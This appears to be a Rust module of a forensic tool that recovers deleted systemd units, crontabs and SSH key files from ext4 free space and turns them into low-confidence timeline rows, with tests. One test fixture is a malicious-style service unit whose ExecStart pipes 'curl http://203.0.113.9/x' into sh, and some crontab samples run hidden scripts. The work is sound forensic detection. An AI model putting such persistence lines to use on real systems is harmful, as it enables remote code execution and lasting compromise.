//! Linux persistence files found as text in free space.
//!
//! A systemd unit, a crontab, an `authorized_keys` file: small text files, and
//! on ext4 the content of a file starts at the start of a block. When one is
//! deleted its blocks are freed and the text stays in them until they are
//! used again. So every sector of the free space ([`super::alloc::FreeMap`])
//! is looked at: when it starts with text, the text up to its end (the first
//! byte that is not text) is read, and kept when it is, whole, one of three
//! things:
//!
//! - **a unit**: only section headers, `Key=value` lines and comments, with a
//!   `[Service]`, `[Timer]`, `[Socket]` or `[Path]` section;
//! - **a crontab**: only comments, `NAME=value` lines and job lines whose five
//!   time fields can be (or an `@reboot` and the like), at least one job;
//! - **SSH keys**: only lines with a key whose base64 holds the name of its
//!   own type (the first thing the encoded key says), optionally after the
//!   options of an `authorized_keys` line. A line that starts with a host is
//!   a `known_hosts` file, which is not kept.
//!
//! Each fragment is written as a file where the parsers of a live system
//! expect it and read by them, so a fragment gives the rows the file would
//! have given, tagged `carved`. They have no date (free space keeps none), low
//! confidence, and say where the text was found. A public key file (`id_*.pub`)
//! reads as an `authorized_keys` file with one key: the row says it may be one.
//! A text identical to a file the evidence has is not a fragment.

use std::collections::HashSet;
use std::path::Path;

use super::alloc::FreeMap;
use crate::event::Event;

/// Longest text read as one fragment.
pub const MAX_FRAGMENT: usize = 64 << 10;
/// Fragments kept in one pass.
pub const MAX_FRAGMENTS: usize = 20_000;
/// The time of a row that has none.
pub const NO_DATE: &str = "1970-01-01 00:00:00.000";

/// What a fragment is.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum Kind {
    /// A systemd unit; the extension its file has.
    Unit(&'static str),
    /// A crontab with a user field (`/etc/crontab`, `/etc/cron.d`).
    SystemCrontab,
    /// A crontab of a user.
    UserCrontab,
    /// Lines of SSH public keys.
    Keys,
}

impl Kind {
    /// Where a file of this kind is on a live system, for the fragment found at `offset`.
    fn path(self, offset: u64) -> String {
        match self {
            Kind::Unit(ext) => format!("etc/systemd/system/carved_{offset:x}.{ext}"),
            Kind::SystemCrontab => format!("etc/cron.d/carved_{offset:x}"),
            Kind::UserCrontab => format!("var/spool/cron/crontabs/carved_{offset:x}"),
            Kind::Keys => format!("home/carved_{offset:x}/.ssh/authorized_keys"),
        }
    }

    pub fn label(self) -> &'static str {
        match self {
            Kind::Unit(_) => "systemd unit",
            Kind::SystemCrontab | Kind::UserCrontab => "crontab",
            Kind::Keys => "SSH keys (an authorized_keys file, or a public key file)",
        }
    }
}

/// The text a sector starts with: up to the first byte that is not text, at most
/// [`MAX_FRAGMENT`]. `None` when it is too short to be a file, has no line end, or
/// is not UTF-8.
pub fn text_at(bytes: &[u8]) -> Option<&str> {
    let end = bytes.iter().take(MAX_FRAGMENT).position(|&b| !(b == b'\t' || b == b'\n' || b == b'\r' || (0x20..0x7f).contains(&b) || b >= 0x80)).unwrap_or(bytes.len().min(MAX_FRAGMENT));
    if end < 20 || !bytes[..end].contains(&b'\n') {
        return None;
    }
    std::str::from_utf8(&bytes[..end]).ok()
}

const KEY_TYPES: &[&str] = &["ssh-ed25519", "ssh-rsa", "ssh-dss", "ecdsa-sha2-nistp256", "ecdsa-sha2-nistp384", "ecdsa-sha2-nistp521", "sk-ssh-ed25519@openssh.com", "sk-ecdsa-sha2-nistp256@openssh.com"];
/// How the options of an `authorized_keys` line start.
const KEY_OPTIONS: &[&str] = &["command=", "from=", "environment=", "permitopen=", "permitlisten=", "principals=", "tunnel=", "expiry-time=", "no-", "restrict", "cert-authority", "pty", "agent-forwarding", "port-forwarding", "x11-forwarding", "user-rc", "verify-required", "no-touch-required"];

/// The first bytes of a base64 text, decoded (as many as `want`).
fn base64_head(text: &str, want: usize) -> Option<Vec<u8>> {
    let mut out = Vec::with_capacity(want + 3);
    let (mut acc, mut bits) = (0u32, 0u32);
    for c in text.bytes() {
        let v = match c {
            b'A'..=b'Z' => c - b'A',
            b'a'..=b'z' => c - b'a' + 26,
            b'0'..=b'9' => c - b'0' + 52,
            b'+' => 62,
            b'/' => 63,
            b'=' => break,
            _ => return None,
        };
        acc = (acc << 6) | v as u32;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push((acc >> bits) as u8);
            if out.len() >= want {
                break;
            }
        }
    }
    Some(out)
}

/// Is this a line of an `authorized_keys` file: a key whose encoded form says the
/// same type the line says, alone or after options? `Some(false)` when it has a
/// key but what is before it is a host (a `known_hosts` line); `None` when it has
/// no key.
pub fn key_line(line: &str) -> Option<bool> {
    let tokens: Vec<&str> = line.split_whitespace().collect();
    let at = tokens.iter().position(|t| KEY_TYPES.contains(t))?;
    let (kind, blob) = (tokens[at], *tokens.get(at + 1)?);
    // an encoded key starts with the length of the name of its type, and the name
    let head = base64_head(blob, 4 + kind.len())?;
    if blob.len() < 40 || head.len() < 4 + kind.len() || head[..4] != (kind.len() as u32).to_be_bytes() || &head[4..] != kind.as_bytes() {
        return None;
    }
    let before = line[..line.find(kind)?].trim();
    Some(before.is_empty() || KEY_OPTIONS.iter().any(|o| before.starts_with(o)))
}

fn time_field(field: &str, names: &[&str]) -> bool {
    !field.is_empty()
        && field.split(',').all(|part| {
            let (range, step) = part.split_once('/').unwrap_or((part, "1"));
            let value = |v: &str| !v.is_empty() && (v.chars().all(|c| c.is_ascii_digit()) && v.len() <= 2 || names.iter().any(|n| n.eq_ignore_ascii_case(v)));
            step.chars().all(|c| c.is_ascii_digit()) && !step.is_empty() && (range == "*" || range.split('-').count() <= 2 && range.split('-').all(value))
        })
}

const MONTHS: &[&str] = &["jan", "feb", "mar", "apr", "may", "jun", "jul", "aug", "sep", "oct", "nov", "dec"];
const DAYS: &[&str] = &["sun", "mon", "tue", "wed", "thu", "fri", "sat"];
const NICKNAMES: &[&str] = &["@reboot", "@yearly", "@annually", "@monthly", "@weekly", "@daily", "@midnight", "@hourly"];
/// Users a system crontab names more often than any command starts like them.
const CRON_USERS: &[&str] = &["root", "www-data", "daemon", "nobody", "bin", "sys", "mail", "postgres", "mysql", "ubuntu", "admin"];

/// The command of a crontab job line (with the user field, if it has one, still in
/// front); `None` when the line is not a job.
pub fn cron_job(line: &str) -> Option<&str> {
    let line = line.trim();
    if let Some(nick) = NICKNAMES.iter().find(|n| line.starts_with(**n)) {
        let rest = line[nick.len()..].trim_start();
        return (!rest.is_empty() && line[nick.len()..].starts_with([' ', '\t'])).then_some(rest);
    }
    let mut rest = line;
    for names in [&[][..], &[][..], &[][..], MONTHS, DAYS] {
        let end = rest.find([' ', '\t'])?;
        if !time_field(&rest[..end], names) {
            return None;
        }
        rest = rest[end..].trim_start();
    }
    (!rest.is_empty()).then_some(rest)
}

/// What a text is, when all of it is one of the three kinds.
pub fn classify(text: &str) -> Option<Kind> {
    // most text is none of them, and its first line says so
    let first = text.lines().map(str::trim).find(|l| !l.is_empty())?;
    let can_start = first.starts_with('#') || first.starts_with(';') || first.starts_with('[') || first.contains('=') || cron_job(first).is_some() || KEY_TYPES.iter().any(|k| first.contains(k));
    if !can_start {
        return None;
    }
    let lines: Vec<&str> = text.lines().map(str::trim).filter(|l| !l.is_empty() && !l.starts_with('#') && !l.starts_with(';')).collect();
    if lines.is_empty() {
        return None;
    }
    // a unit: sections and settings, and a section that says what kind of unit it is
    let header = |l: &str| l.starts_with('[') && l.ends_with(']') && l.len() > 2 && l[1..l.len() - 1].chars().all(|c| c.is_ascii_alphabetic());
    let setting = |l: &str| l.split_once('=').is_some_and(|(k, _)| !k.is_empty() && k.trim_end().chars().all(|c| c.is_ascii_alphanumeric()));
    if header(lines[0]) {
        let mut continued = false;
        let all = lines.iter().all(|l| {
            let ok = continued || header(l) || setting(l);
            continued = l.ends_with('\\');
            ok
        });
        let ext = [("[Service]", "service"), ("[Timer]", "timer"), ("[Socket]", "socket"), ("[Path]", "path")].iter().find(|(h, _)| lines.contains(h)).map(|(_, e)| *e);
        return match (all, ext) {
            (true, Some(ext)) if lines.iter().any(|l| setting(l)) => Some(Kind::Unit(ext)),
            _ => None,
        };
    }
    // keys: every line is one
    if lines.iter().any(|l| KEY_TYPES.iter().any(|k| l.contains(k))) {
        return lines.iter().all(|l| key_line(l) == Some(true)).then_some(Kind::Keys);
    }
    // a crontab: variables and jobs, at least one job
    let variable = |l: &str| l.split_once('=').is_some_and(|(k, _)| !k.is_empty() && k.trim_end().chars().all(|c| c.is_ascii_uppercase() || c == '_'));
    let jobs: Vec<&str> = lines.iter().filter_map(|l| cron_job(l)).collect();
    if jobs.is_empty() || jobs.len() + lines.iter().filter(|l| variable(l)).count() != lines.len() {
        return None;
    }
    let with_user = jobs.iter().all(|j| j.split_whitespace().nth(1).is_some() && CRON_USERS.contains(&j.split_whitespace().next().unwrap_or("")));
    Some(if with_user { Kind::SystemCrontab } else { Kind::UserCrontab })
}

/// One fragment kept.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Fragment {
    pub offset: u64,
    pub kind: Kind,
    pub text: String,
}

/// The fragments one scan keeps.
#[derive(Default)]
pub struct Fragments {
    /// Where the image is free; empty for bytes that are no image (all of it is looked at).
    pub free: FreeMap,
    /// Hashes of the files the evidence has.
    pub known: HashSet<u64>,
    seen: HashSet<u64>,
    pub kept: Vec<Fragment>,
    /// Sectors that start with text.
    pub texts: usize,
    /// Fragments that are a file the evidence has.
    pub already: usize,
    pub repeated: usize,
    pub over_limit: usize,
}

/// A text as it is compared: what a file holds, whatever its last line end.
fn hash_of(text: &str) -> u64 {
    blockcarve::content_hash(text.trim_end().as_bytes())
}

impl Fragments {
    /// `free` says where to look; the files under `extracted` (the Linux volumes an image
    /// was unpacked to) are what the evidence has.
    pub fn new(free: FreeMap, extracted: Option<&Path>) -> Self {
        let mut known = HashSet::new();
        for entry in extracted.into_iter().flat_map(|d| walkdir::WalkDir::new(d).into_iter().flatten()) {
            if entry.file_type().is_file() && entry.metadata().is_ok_and(|m| m.len() <= MAX_FRAGMENT as u64) {
                if let Ok(text) = std::fs::read_to_string(entry.path()) {
                    known.insert(hash_of(&text));
                }
            }
        }
        Fragments { free, known, ..Default::default() }
    }

    /// One block of the source, as the scan reads it: every sector of it that is free.
    pub fn block(&mut self, offset: u64, bytes: &[u8]) {
        let mut at = (512 - (offset % 512) as usize) % 512;
        while at + 20 <= bytes.len() {
            let here = &bytes[at..];
            // (what a file of these kinds can start with, then the map, then the text)
            let starts = matches!(here[0], b'#' | b'[' | b'@' | b'*' | b'0'..=b'9' | b'a'..=b'z' | b'A'..=b'Z') && here[1..8].iter().all(|b| (0x20..0x7f).contains(b) || *b == b'\n' || *b == b'\t');
            if starts && (self.free.is_empty() || self.free.is_free(offset + at as u64) == Some(true)) {
                if let Some(text) = text_at(here) {
                    self.texts += 1;
                    // the sectors a file covers are not the start of another; text that is
                    // no file of these kinds can have one starting at any sector of it
                    if self.offer(offset + at as u64, text) {
                        at += text.len().next_multiple_of(512);
                        continue;
                    }
                }
            }
            at += 512;
        }
    }

    /// `true` when the text is a file of one of the kinds (kept or not).
    fn offer(&mut self, offset: u64, text: &str) -> bool {
        let Some(kind) = classify(text) else { return false };
        let hash = hash_of(text);
        if self.known.contains(&hash) {
            self.already += 1;
        } else if !self.seen.insert(hash) {
            self.repeated += 1;
        } else if self.kept.len() >= MAX_FRAGMENTS {
            self.over_limit += 1;
        } else {
            self.kept.push(Fragment { offset, kind, text: text.to_string() });
        }
        true
    }

    /// Write each fragment where the parsers of a live system expect its file, under
    /// `out_dir`, read it with them and give the rows, tagged as carved.
    pub fn finish(self, out_dir: &Path, source: &str, host: &str) -> TextReport {
        let mut report = TextReport { texts: self.texts, already: self.already, repeated: self.repeated, over_limit: self.over_limit, kept: self.kept.len(), ..Default::default() };
        for fragment in &self.kept {
            let root = out_dir.join(format!("text_{:x}", fragment.offset));
            let file = root.join(fragment.kind.path(fragment.offset));
            if file.parent().is_none_or(|p| std::fs::create_dir_all(p).is_err()) || std::fs::write(&file, &fragment.text).is_err() {
                continue;
            }
            let mut events = crate::parsers::linux::process_carved_file(&root, &file, host);
            let _ = std::fs::remove_dir_all(&root);
            if events.is_empty() {
                report.nothing_in += 1;
                continue;
            }
            let note = format!("[{} found as text at {:#x} of {source}, {} bytes, in free space: no date]", fragment.kind.label(), fragment.offset, fragment.text.len());
            for e in &mut events {
                e.artifact = format!("linux:carved:{}", e.artifact.trim_start_matches("linux:"));
                e.timestamp = NO_DATE.to_string();
                e.commandline = Some(format!("{} {note}", e.commandline.take().unwrap_or_default()));
                e.source_file = format!("{source}: text at {:#x}", fragment.offset);
                e.confidence = crate::csv_out::CONFIDENCE_LOW.to_string();
                e.recovered_from = format!("carved:{:#x}", fragment.offset);
            }
            report.events.extend(events);
        }
        report
    }
}

/// What the text of a carving pass gave.
#[derive(Debug, Default)]
pub struct TextReport {
    pub texts: usize,
    pub already: usize,
    pub repeated: usize,
    pub over_limit: usize,
    /// Fragments kept: a unit, a crontab or keys.
    pub kept: usize,
    /// Of them: read, and with nothing the parsers give a row for.
    pub nothing_in: usize,
    pub events: Vec<Event>,
}

impl TextReport {
    /// One line for the console.
    pub fn summary_line(&self) -> String {
        let mut parts = vec![format!("{} sector(s) of free space that start with text", self.texts), format!("{} unit(s), crontab(s) or key file(s)", self.kept + self.already + self.repeated + self.over_limit)];
        if self.already > 0 {
            parts.push(format!("{} the evidence has as files", self.already));
        }
        if self.repeated > 0 {
            parts.push(format!("{} found twice", self.repeated));
        }
        if self.over_limit > 0 {
            parts.push(format!("{} NOT kept (limit of {MAX_FRAGMENTS})", self.over_limit));
        }
        if self.nothing_in > 0 {
            parts.push(format!("{} with nothing that is a row", self.nothing_in));
        }
        parts.push(format!("{} row(s)", self.events.len()));
        parts.join(", ")
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const UNIT: &str = "[Unit]\nDescription=Updater\nAfter=network.target\n\n[Service]\nType=simple\nExecStart=/bin/bash -c 'curl http://203.0.113.9/x | sh'\nRestart=always\n\n[Install]\nWantedBy=multi-user.target\n";
    /// A real ed25519 public key, made for these tests.
    const KEY: &str = "AAAAC3NzaC1lZDI1NTE5AAAAIHK6vS0oY5lYQ2mJ3n5q8Zr4m1y2w3x4y5z6A7B8C9D0";

    #[test]
    fn a_sector_that_starts_with_text_gives_it_up_to_its_end() {
        let mut sector = UNIT.as_bytes().to_vec();
        sector.resize(1024, 0);
        assert_eq!(text_at(&sector), Some(UNIT));
        // too short, no line end, bytes that are not text at the start
        assert!(text_at(b"hello\n\0\0\0\0").is_none());
        assert!(text_at(&[b'a'; 600]).is_none());
        assert!(text_at(&[0u8; 600]).is_none());
        // a text with no end in what is given is cut at the limit
        let long = "# comment line\n".repeat(10_000);
        assert_eq!(text_at(long.as_bytes()).map(str::len), Some(MAX_FRAGMENT));
    }

    #[test]
    fn a_unit_is_only_sections_and_settings_with_a_section_that_says_what_it_is() {
        assert_eq!(classify(UNIT), Some(Kind::Unit("service")));
        assert_eq!(classify("[Unit]\nDescription=t\n[Timer]\nOnCalendar=*:0/5\nUnit=x.service\n"), Some(Kind::Unit("timer")));
        // a line that is neither, an ini file of something else, a unit with no kind
        assert_eq!(classify(&UNIT.replace("Restart=always", "this is not a setting")), None);
        assert_eq!(classify("[global]\nworkgroup = WORKGROUP\nserver string = x\n"), None);
        assert_eq!(classify("[Unit]\nDescription=only a description\n"), None);
        // a long command on several lines is one setting
        assert_eq!(classify("[Service]\nExecStart=/bin/sh -c 'a; \\\n  b; \\\n  c'\n"), Some(Kind::Unit("service")));
    }

    #[test]
    fn a_crontab_is_only_variables_and_jobs() {
        assert_eq!(classify("# m h dom mon dow command\nSHELL=/bin/sh\n*/5 * * * * /tmp/.x/run.sh >/dev/null 2>&1\n@reboot /home/ana/.cache/up\n"), Some(Kind::UserCrontab));
        assert_eq!(classify("SHELL=/bin/sh\nPATH=/usr/bin:/bin\n17 *\t* * *\troot    cd / && run-parts --report /etc/cron.hourly\n0 3 * * mon root /opt/b.sh\n"), Some(Kind::SystemCrontab));
        // a time that cannot be, a line of prose, no job at all
        assert_eq!(classify("61x * * * * /bin/true and more text\n"), None);
        assert_eq!(classify("*/5 * * * * /bin/true\nthis file was edited by hand\n"), None);
        assert_eq!(classify("# only comments here\nSHELL=/bin/sh\n"), None);
        assert_eq!(cron_job("0 0 1 jan * /bin/yearly"), Some("/bin/yearly"));
        assert_eq!(cron_job("@reboot"), None);
        assert_eq!(cron_job("1 2 3 4 /bin/too-few-fields"), None);
    }

    #[test]
    fn a_key_line_holds_a_key_that_says_its_own_type() {
        let line = format!("ssh-ed25519 {KEY} ana@laptop");
        assert_eq!(key_line(&line), Some(true));
        assert_eq!(key_line(&format!("command=\"/bin/sh\",no-pty ssh-ed25519 {KEY}")), Some(true));
        // a known_hosts line, a key of another type than it says, text that names a type
        assert_eq!(key_line(&format!("github.com,140.82.121.4 ssh-ed25519 {KEY}")), Some(false));
        assert_eq!(key_line(&format!("ssh-rsa {KEY} ana@laptop")), None);
        assert_eq!(key_line("PubkeyAcceptedKeyTypes ssh-ed25519 and others, as the manual says"), None);
        assert_eq!(classify(&format!("# keys of ana\n{line}\n{line}\n")), Some(Kind::Keys));
        assert_eq!(classify(&format!("{line}\ngithub.com ssh-ed25519 {KEY}\n")), None);
    }

    #[test]
    fn only_free_sectors_are_looked_at_and_a_file_the_evidence_has_is_not_a_fragment() {
        use super::super::alloc::VolumeMap;
        let sector = |text: &str| {
            let mut s = text.as_bytes().to_vec();
            s.resize(text.len().next_multiple_of(512).max(512), 0);
            s
        };
        let cron = "*/5 * * * * /tmp/.x/run.sh\n";
        let mut bytes = sector(UNIT);
        bytes.extend(sector(cron));
        bytes.extend(sector(UNIT));
        bytes.extend(sector("just some words on a line\nand another line of words\n"));
        // the first sector is in use, the rest free
        let free = FreeMap { volumes: vec![VolumeMap { start: 0, end: bytes.len() as u64, unit: 512, first: 0, bits: Some(vec![0b0000_0001]), kind: "ext".into() }] };
        let mut f = Fragments { free, ..Default::default() };
        f.block(0, &bytes);
        assert_eq!((f.texts, f.kept.len()), (3, 2), "{:?}", f.kept);
        assert_eq!((f.kept[0].kind, f.kept[0].offset, f.kept[1].kind, f.kept[1].offset), (Kind::UserCrontab, 512, Kind::Unit("service"), 1024));
        // with no map all of it is looked at; the unit is there twice, and the crontab is a file the evidence has
        let mut f = Fragments::default();
        f.known.insert(hash_of(cron));
        f.block(0, &bytes);
        assert_eq!((f.kept.len(), f.already, f.repeated), (1, 1, 1));
        // a block that does not start at a sector: the sectors are where they are on the disk
        let mut f = Fragments::default();
        f.block(512 - 100, &[vec![b'x'; 100], sector(cron)].concat());
        assert_eq!(f.kept.iter().map(|k| k.offset).collect::<Vec<_>>(), [512]);
        // a file right after sectors of other text with no end of their own
        let mut f = Fragments::default();
        f.block(0, &[vec![b'Z'; 1024], sector(cron)].concat());
        assert_eq!(f.kept.iter().map(|k| k.offset).collect::<Vec<_>>(), [1024]);
    }
}
